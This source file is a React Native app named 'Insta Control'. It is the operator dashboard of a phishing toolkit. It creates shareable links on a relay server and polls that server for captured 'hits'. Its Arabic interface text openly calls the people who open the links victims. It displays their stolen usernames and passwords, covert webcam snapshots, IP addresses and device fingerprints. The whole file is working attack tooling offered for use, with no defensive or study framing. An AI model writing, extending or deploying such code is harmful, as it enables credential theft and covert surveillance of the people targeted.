import React, { useState, useEffect, useCallback } from 'react';
import {
  SafeAreaView, View, Text, TextInput, TouchableOpacity, ScrollView,
  StyleSheet, ActivityIndicator, Image, Alert, Share,
  StatusBar, RefreshControl,
} from 'react-native';
import AsyncStorage from '@react-native-async-storage/async-storage';
import Clipboard from '@react-native-clipboard/clipboard';

const DEFAULT_SERVER = 'https://your-relay.onrender.com';
const STORAGE_KEY = 'relay_server';

const C = {
  bg: '#0d1117',
  card: '#161b22',
  input: '#0d1117',
  border: '#30363d',
  borderSoft: '#21262d',
  text: '#e6edf3',
  muted: '#7d8590',
  blue: '#1f6feb',
  blueLight: '#58a6ff',
  green: '#238636',
  greenLight: '#3fb950',
  red: '#da3633',
  redLight: '#f85149',
  purple: '#8957e5',
  amber: '#d29922',
};

type LinkT = { id: string; createdAt: number; hits: number };
type HitT = {
  id: string;
  linkId: string;
  type: 'cred' | 'snap';
  time: number;
  ip: string;
  userAgent: string;
  username?: string;
  password?: string;
  fingerprint?: any;
  imageFile?: string;
};

type Tab = 'links' | 'hits' | 'settings';

export default function App() {
  const [tab, setTab] = useState<Tab>('links');
  const [server, setServer] = useState(DEFAULT_SERVER);
  const [serverInput, setServerInput] = useState(DEFAULT_SERVER);
  const [links, setLinks] = useState<LinkT[]>([]);
  const [hits, setHits] = useState<HitT[]>([]);
  const [lastTime, setLastTime] = useState(0);
  const [loading, setLoading] = useState(false);
  const [refreshing, setRefreshing] = useState(false);
  const [online, setOnline] = useState(false);
  const [filter, setFilter] = useState<'all' | 'cred' | 'snap'>('all');

  useEffect(() => {
    AsyncStorage.getItem(STORAGE_KEY).then(v => {
      if (v) {
        setServer(v);
        setServerInput(v);
      }
    }).catch(() => {});
  }, []);

  const poll = useCallback(async () => {
    try {
      const r = await fetch(`${server}/api/data?since=${lastTime}`);
      if (!r.ok) throw 0;
      const d = await r.json();
      setOnline(true);
      setLinks(d.links || []);
      if (d.hits && d.hits.length) {
        setHits(prev => {
          const seen = new Set(prev.map(h => h.id));
          const fresh = d.hits.filter((h: HitT) => !seen.has(h.id));
          return [...prev, ...fresh];
        });
        const maxT = Math.max(...d.hits.map((h: HitT) => h.time));
        if (maxT > lastTime) setLastTime(maxT);
      }
    } catch {
      setOnline(false);
    }
  }, [server, lastTime]);

  useEffect(() => {
    poll();
    const iv = setInterval(poll, 3000);
    return () => clearInterval(iv);
  }, [poll]);

  const onRefresh = async () => {
    setRefreshing(true);
    await poll();
    setRefreshing(false);
  };

  const createLink = async () => {
    setLoading(true);
    try {
      const r = await fetch(`${server}/api/links`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: '{}',
      });
      const d = await r.json();
      if (d.ok) {
        await poll();
        Alert.alert('تم إنشاء الرابط', 'اضغط نسخ أو مشاركة لإرساله');
      }
    } catch {
      Alert.alert('خطأ', 'تعذر الاتصال بالسيرفر');
    } finally {
      setLoading(false);
    }
  };

  const deleteLink = (id: string) => {
    Alert.alert('حذف الرابط', 'هل أنت متأكد؟', [
      { text: 'إلغاء', style: 'cancel' },
      {
        text: 'حذف',
        style: 'destructive',
        onPress: async () => {
          try {
            await fetch(`${server}/api/links/${id}`, { method: 'DELETE' });
            await poll();
          } catch {}
        },
      },
    ]);
  };

  const fullLink = (id: string) => `${server}/l/${id}`;

  const copyLink = (id: string) => {
    const url = fullLink(id);
    Clipboard.setString(url);
    Alert.alert('تم النسخ', url);
  };

  const shareLink = (id: string) => {
    Share.share({ message: fullLink(id), title: 'رابط' });
  };

  const saveServer = async () => {
    const clean = serverInput.trim().replace(/\/$/, '');
    if (!clean.startsWith('http')) {
      Alert.alert('خطأ', 'الرابط يجب أن يبدأ بـ http أو https');
      return;
    }
    await AsyncStorage.setItem(STORAGE_KEY, clean);
    setServer(clean);
    setHits([]);
    setLastTime(0);
    Alert.alert('تم', 'تم حفظ رابط السيرفر');
  };

  const fmtTime = (t: number) => new Date(t).toLocaleString('ar-EG');

  const filteredHits = hits
    .filter(h => (filter === 'all' ? true : h.type === filter))
    .slice()
    .sort((a, b) => b.time - a.time);

  const credCount = hits.filter(h => h.type === 'cred').length;
  const snapCount = hits.filter(h => h.type === 'snap').length;

  const Stat = ({ label, value, color }: { label: string; value: string; color: string }) => (
    <View style={styles.stat}>
      <Text style={[styles.statValue, { color }]}>{value}</Text>
      <Text style={styles.statLabel}>{label}</Text>
    </View>
  );

  const Chip = ({ k, t }: { k: 'all' | 'cred' | 'snap'; t: string }) => (
    <TouchableOpacity
      style={[styles.chip, filter === k && styles.chipOn]}
      onPress={() => setFilter(k)}
      activeOpacity={0.7}
    >
      <Text style={[styles.chipText, filter === k && styles.chipTextOn]}>{t}</Text>
    </TouchableOpacity>
  );

  const InfoRow = ({ k, v }: { k: string; v: string }) => (
    <View style={styles.infoRow}>
      <Text style={styles.infoK}>{k}</Text>
      <Text style={styles.infoV} numberOfLines={2}>{v}</Text>
    </View>
  );

  const renderLinks = () => (
    <ScrollView
      style={{ flex: 1 }}
      contentContainerStyle={{ padding: 16, paddingBottom: 40 }}
      refreshControl={<RefreshControl refreshing={refreshing} onRefresh={onRefresh} tintColor={C.blueLight} />}
    >
      <TouchableOpacity style={styles.newBtn} onPress={createLink} disabled={loading} activeOpacity={0.85}>
        {loading ? (
          <ActivityIndicator color="#fff" />
        ) : (
          <>
            <Text style={styles.newBtnPlus}>+</Text>
            <Text style={styles.newBtnText}>إنشاء رابط جديد</Text>
          </>
        )}
      </TouchableOpacity>

      {links.length === 0 && (
        <View style={styles.emptyBox}>
          <Text style={styles.emptyIcon}>🔗</Text>
          <Text style={styles.emptyTitle}>لا توجد روابط بعد</Text>
          <Text style={styles.emptySub}>اضغط الزر أعلاه لإنشاء أول رابط</Text>
        </View>
      )}

      {links.slice().reverse().map(l => (
        <View key={l.id} style={styles.card}>
          <View style={styles.cardHead}>
            <View style={styles.linkBadge}>
              <Text style={styles.linkBadgeText}>#{l.id}</Text>
            </View>
            <View style={styles.hitsPill}>
              <Text style={styles.hitsPillText}>{l.hits} ضربة</Text>
            </View>
          </View>

          <Text style={styles.linkUrl} selectable numberOfLines={1}>{fullLink(l.id)}</Text>

          <View style={styles.actionsRow}>
            <TouchableOpacity style={[styles.actionBtn, styles.actionCopy]} onPress={() => copyLink(l.id)} activeOpacity={0.7}>
              <Text style={styles.actionText}>نسخ</Text>
            </TouchableOpacity>
            <TouchableOpacity style={[styles.actionBtn, styles.actionShare]} onPress={() => shareLink(l.id)} activeOpacity={0.7}>
              <Text style={styles.actionText}>مشاركة</Text>
            </TouchableOpacity>
            <TouchableOpacity style={[styles.actionBtn, styles.actionDel]} onPress={() => deleteLink(l.id)} activeOpacity={0.7}>
              <Text style={styles.actionText}>حذف</Text>
            </TouchableOpacity>
          </View>
        </View>
      ))}
    </ScrollView>
  );

  const renderHits = () => (
    <View style={{ flex: 1 }}>
      <View style={styles.filtersRow}>
        <Chip k="all" t={`الكل (${hits.length})`} />
        <Chip k="cred" t={`بيانات (${credCount})`} />
        <Chip k="snap" t={`صور (${snapCount})`} />
      </View>

      <ScrollView
        style={{ flex: 1 }}
        contentContainerStyle={{ padding: 16, paddingTop: 8, paddingBottom: 40 }}
        refreshControl={<RefreshControl refreshing={refreshing} onRefresh={onRefresh} tintColor={C.blueLight} />}
      >
        {filteredHits.length === 0 && (
          <View style={styles.emptyBox}>
            <Text style={styles.emptyIcon}>📭</Text>
            <Text style={styles.emptyTitle}>لا توجد ضربات</Text>
            <Text style={styles.emptySub}>البيانات تظهر هنا تلقائياً لما يفتح الضحية رابطك</Text>
          </View>
        )}

        {filteredHits.map(h => (
          <View key={h.id} style={styles.card}>
            <View style={styles.cardHead}>
              <View style={[
                styles.typeBadge,
                { backgroundColor: h.type === 'cred' ? C.blue + '25' : C.purple + '25' },
              ]}>
                <Text style={[
                  styles.typeBadgeText,
                  { color: h.type === 'cred' ? C.blueLight : '#c297ff' },
                ]}>
                  {h.type === 'cred' ? '🔑 بيانات دخول' : '📷 صورة كاميرا'}
                </Text>
              </View>
              <Text style={styles.timeText}>{fmtTime(h.time)}</Text>
            </View>

            {h.type === 'cred' && (
              <View style={styles.infoBox}>
                <InfoRow k="المستخدم" v={h.username || '—'} />
                <InfoRow k="كلمة المرور" v={h.password || '—'} />
                <InfoRow k="IP" v={h.ip} />
                <InfoRow k="المتصفح" v={h.userAgent} />
              </View>
            )}

            {h.type === 'snap' && (
              <>
                {h.imageFile && (
                  <Image
                    source={{ uri: `${server}/api/img/${h.imageFile}` }}
                    style={styles.webcam}
                    resizeMode="cover"
                  />
                )}
                <View style={styles.infoBox}>
                  <InfoRow k="IP" v={h.ip} />
                  <InfoRow k="الشاشة" v={h.fingerprint?.screen ? `${h.fingerprint.screen.width}×${h.fingerprint.screen.height}` : '—'} />
                  <InfoRow k="كرت الشاشة" v={h.fingerprint?.gpu?.renderer || '—'} />
                  <InfoRow k="النظام" v={h.fingerprint?.platform || '—'} />
                  <InfoRow k="اللغة" v={h.fingerprint?.language || '—'} />
                  <InfoRow k="المنطقة الزمنية" v={h.fingerprint?.timezone || '—'} />
                  <InfoRow k="الأنوية" v={String(h.fingerprint?.hardwareConcurrency || '—')} />
                  <InfoRow k="البطارية" v={h.fingerprint?.battery ? `${Math.round(h.fingerprint.battery.level * 100)}% ${h.fingerprint.battery.charging ? '⚡' : ''}` : '—'} />
                </View>
              </>
            )}
          </View>
        ))}
      </ScrollView>
    </View>
  );

  const renderSettings = () => (
    <ScrollView style={{ flex: 1 }} contentContainerStyle={{ padding: 16, paddingBottom: 40 }}>
      <Text style={styles.sectionLabel}>رابط السيرفر (Relay)</Text>
      <TextInput
        style={styles.input}
        value={serverInput}
        onChangeText={setServerInput}
        placeholder="https://your-relay.onrender.com"
        placeholderTextColor={C.muted}
        autoCapitalize="none"
        autoCorrect={false}
        keyboardType="url"
      />
      <TouchableOpacity style={styles.saveBtn} onPress={saveServer} activeOpacity={0.85}>
        <Text style={styles.saveBtnText}>حفظ</Text>
      </TouchableOpacity>

      <View style={styles.hintBox}>
        <Text style={styles.hintTitle}>كيف تعمل المنظومة؟</Text>
        <Text style={styles.hintLine}>• السيرفر يستقبل البيانات من صفحة الضحية</Text>
        <Text style={styles.hintLine}>• التطبيق يسحب البيانات كل 3 ثوانٍ</Text>
        <Text style={styles.hintLine}>• ارفع السيرفر مرة واحدة على Render / Railway</Text>
        <Text style={styles.hintLine}>• HTTPS إلزامي للكاميرا</Text>
      </View>

      <View style={styles.hintBox}>
        <Text style={styles.hintTitle}>معلومات</Text>
        <Text style={styles.hintLine}>• عدد الروابط: {links.length}</Text>
        <Text style={styles.hintLine}>• إجمالي الضربات: {hits.length}</Text>
        <Text style={styles.hintLine}>• حالة الاتصال: {online ? 'متصل ✅' : 'غير متصل ❌'}</Text>
      </View>
    </ScrollView>
  );

  return (
    <SafeAreaView style={styles.root}>
      <StatusBar barStyle="light-content" backgroundColor={C.bg} />

      <View style={styles.header}>
        <View>
          <Text style={styles.headerTitle}>Insta Control</Text>
          <Text style={styles.headerSub}>لوحة تحكم</Text>
        </View>
        <View style={styles.onlinePill}>
          <View style={[styles.dot, { backgroundColor: online ? C.greenLight : C.redLight }]} />
          <Text style={styles.onlineText}>{online ? 'متصل' : 'غير متصل'}</Text>
        </View>
      </View>

      <View style={styles.statsRow}>
        <Stat label="روابط" value={String(links.length)} color={C.blueLight} />
        <Stat label="ضربات" value={String(hits.length)} color={C.greenLight} />
        <Stat label="بيانات" value={String(credCount)} color={C.amber} />
        <Stat label="صور" value={String(snapCount)} color="#c297ff" />
      </View>

      <View style={styles.tabs}>
        {([
          { k: 'links' as Tab, t: 'الروابط' },
          { k: 'hits' as Tab, t: 'الضربات' },
          { k: 'settings' as Tab, t: 'الإعدادات' },
        ]).map(({ k, t }) => (
          <TouchableOpacity
            key={k}
            style={[styles.tab, tab === k && styles.tabOn]}
            onPress={() => setTab(k)}
            activeOpacity={0.7}
          >
            <Text style={[styles.tabText, tab === k && styles.tabTextOn]}>{t}</Text>
          </TouchableOpacity>
        ))}
      </View>

      <View style={{ flex: 1 }}>
        {tab === 'links' && renderLinks()}
        {tab === 'hits' && renderHits()}
        {tab === 'settings' && renderSettings()}
      </View>
    </SafeAreaView>
  );
}

const styles = StyleSheet.create({
  root: { flex: 1, backgroundColor: C.bg },

  header: {
    flexDirection: 'row', justifyContent: 'space-between', alignItems: 'center',
    paddingHorizontal: 16, paddingTop: 8, paddingBottom: 12,
  },
  headerTitle: { fontSize: 22, fontWeight: '800', color: C.text, letterSpacing: 0.3 },
  headerSub: { fontSize: 12, color: C.muted, marginTop: 2 },
  onlinePill: {
    flexDirection: 'row', alignItems: 'center', gap: 6,
    backgroundColor: C.card, borderWidth: 1, borderColor: C.borderSoft,
    paddingHorizontal: 10, paddingVertical: 6, borderRadius: 20,
  },
  dot: { width: 8, height: 8, borderRadius: 4 },
  onlineText: { color: C.text, fontSize: 12, fontWeight: '600' },

  statsRow: { flexDirection: 'row', paddingHorizontal: 16, gap: 8, marginBottom: 12 },
  stat: {
    flex: 1, backgroundColor: C.card, borderWidth: 1, borderColor: C.borderSoft,
    borderRadius: 12, padding: 10, alignItems: 'center',
  },
  statValue: { fontSize: 22, fontWeight: '800' },
  statLabel: { fontSize: 11, color: C.muted, marginTop: 2 },

  tabs: {
    flexDirection: 'row', marginHorizontal: 16, marginBottom: 12,
    backgroundColor: C.card, borderRadius: 10, padding: 4,
    borderWidth: 1, borderColor: C.borderSoft,
  },
  tab: { flex: 1, paddingVertical: 10, alignItems: 'center', borderRadius: 8 },
  tabOn: { backgroundColor: C.blue },
  tabText: { color: C.muted, fontSize: 13, fontWeight: '600' },
  tabTextOn: { color: '#fff' },

  newBtn: {
    flexDirection: 'row', alignItems: 'center', justifyContent: 'center',
    backgroundColor: C.green, borderRadius: 12, paddingVertical: 14,
    marginBottom: 16, gap: 8,
  },
  newBtnPlus: { color: '#fff', fontSize: 22, fontWeight: '700', lineHeight: 24 },
  newBtnText: { color: '#fff', fontSize: 15, fontWeight: '700' },

  card: {
    backgroundColor: C.card, borderRadius: 12, padding: 14,
    marginBottom: 12, borderWidth: 1, borderColor: C.borderSoft,
  },
  cardHead: {
    flexDirection: 'row', justifyContent: 'space-between', alignItems: 'center',
    marginBottom: 10,
  },
  linkBadge: { backgroundColor: C.blue + '25', borderRadius: 6, paddingHorizontal: 8, paddingVertical: 3 },
  linkBadgeText: { color: C.blueLight, fontSize: 12, fontWeight: '700', fontFamily: 'monospace' },
  hitsPill: { backgroundColor: C.borderSoft, borderRadius: 10, paddingHorizontal: 8, paddingVertical: 3 },
  hitsPillText: { color: C.text, fontSize: 11, fontWeight: '600' },

  linkUrl: {
    color: C.text, fontFamily: 'monospace', fontSize: 12,
    backgroundColor: C.input, borderRadius: 8, padding: 10,
    borderWidth: 1, borderColor: C.borderSoft,
  },
  actionsRow: { flexDirection: 'row', gap: 8, marginTop: 10 },
  actionBtn: { flex: 1, paddingVertical: 9, borderRadius: 8, alignItems: 'center' },
  actionCopy: { backgroundColor: C.border },
  actionShare: { backgroundColor: C.blue },
  actionDel: { backgroundColor: C.red },
  actionText: { color: '#fff', fontWeight: '700', fontSize: 13 },

  filtersRow: { flexDirection: 'row', paddingHorizontal: 16, paddingTop: 4, paddingBottom: 4, gap: 8 },
  chip: {
    paddingHorizontal: 12, paddingVertical: 6, borderRadius: 20,
    backgroundColor: C.card, borderWidth: 1, borderColor: C.borderSoft,
  },
  chipOn: { backgroundColor: C.blue, borderColor: C.blue },
  chipText: { color: C.muted, fontSize: 12, fontWeight: '600' },
  chipTextOn: { color: '#fff' },

  typeBadge: { borderRadius: 6, paddingHorizontal: 8, paddingVertical: 4 },
  typeBadgeText: { fontSize: 12, fontWeight: '700' },
  timeText: { color: C.muted, fontSize: 11 },

  infoBox: { marginTop: 10, gap: 6 },
  infoRow: {
    flexDirection: 'row', alignItems: 'flex-start',
    paddingVertical: 4, borderBottomWidth: 1, borderBottomColor: C.borderSoft,
  },
  infoK: { color: C.muted, fontSize: 12, width: 100 },
  infoV: { color: C.text, fontSize: 13, flex: 1, fontFamily: 'monospace' },

  webcam: { width: '100%', height: 220, borderRadius: 10, backgroundColor: C.input, marginTop: 8 },

  emptyBox: { alignItems: 'center', paddingVertical: 60 },
  emptyIcon: { fontSize: 44, marginBottom: 12 },
  emptyTitle: { color: C.text, fontSize: 16, fontWeight: '700' },
  emptySub: { color: C.muted, fontSize: 13, marginTop: 6, textAlign: 'center' },

  sectionLabel: { color: C.muted, fontSize: 12, fontWeight: '600', marginBottom: 8, textTransform: 'uppercase' },
  input: {
    backgroundColor: C.input, borderWidth: 1, borderColor: C.border,
    borderRadius: 10, padding: 14, color: C.text, fontSize: 14,
    marginBottom: 12, fontFamily: 'monospace',
  },
  saveBtn: { backgroundColor: C.blue, borderRadius: 10, paddingVertical: 14, alignItems: 'center' },
  saveBtnText: { color: '#fff', fontSize: 15, fontWeight: '700' },

  hintBox: {
    backgroundColor: C.card, borderRadius: 12, padding: 14,
    borderWidth: 1, borderColor: C.borderSoft, marginTop: 16,
  },
  hintTitle: { color: C.text, fontSize: 14, fontWeight: '700', marginBottom: 8 },
  hintLine: { color: C.muted, fontSize: 13, lineHeight: 22 },
});